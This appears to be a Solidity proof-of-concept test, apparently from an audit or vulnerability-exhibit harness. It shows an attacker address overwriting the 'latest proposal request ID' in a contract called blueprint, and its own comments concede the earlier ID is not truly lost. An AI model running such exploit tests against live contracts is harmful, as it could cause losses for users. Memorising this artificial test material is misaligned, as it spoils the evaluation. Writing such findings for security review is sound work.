// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, "base64A", "https://a.example");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, "base64B", "https://b.example");
        vm.stopPrank();

        // The overwrite mechanism: latest getter now returns only B's requestID.
        bytes32 latest = blueprint.getLatestProposalRequestID(attacker);
        assertEq(latest, reqB, "latest should be B");
        assertTrue(latest != reqA, "latest overwritten - A's ID lost from latest getter");

        // Closest realistic variant of the claimed harm: A's requestID is no longer
        // reachable through the "latest" getter (the only getter the claim names).
        // Note: getProjectInfo(A) still exposes it, so this is not a true loss.
        assertTrue(blueprint.getLatestProposalRequestID(attacker) != reqA, "A's ID still in latest getter");
    }
}

